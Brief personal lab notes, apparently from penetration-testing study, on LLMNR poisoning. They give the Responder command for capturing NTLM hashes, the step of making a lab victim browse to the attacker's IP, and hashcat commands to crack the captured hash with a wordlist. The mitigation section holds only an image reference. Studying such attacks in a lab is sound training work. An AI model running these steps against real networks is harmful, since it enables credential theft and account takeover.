## LLMNR Poisoning
![[Pasted image 20250420145517.png]]

![[Pasted image 20250420145550.png]]

 sudo responder --help
![[Pasted image 20250420150033.png]]

In kali:
- sudo responder -I eth0 -dwPv 

- Goto punisher machine to forcefully create a event:
- Take kali's ip
- In file explorer search for the ip address as //ip
- the ntlm hash is catched by responder in kali
- save hash in a file
- ![[Pasted image 20250420150646.png]]
- hashcat --help | grep NTLM
- hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
- hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --show

### LLMNR Poisoning Mitigation

![[Pasted image 20250420151725.png]]

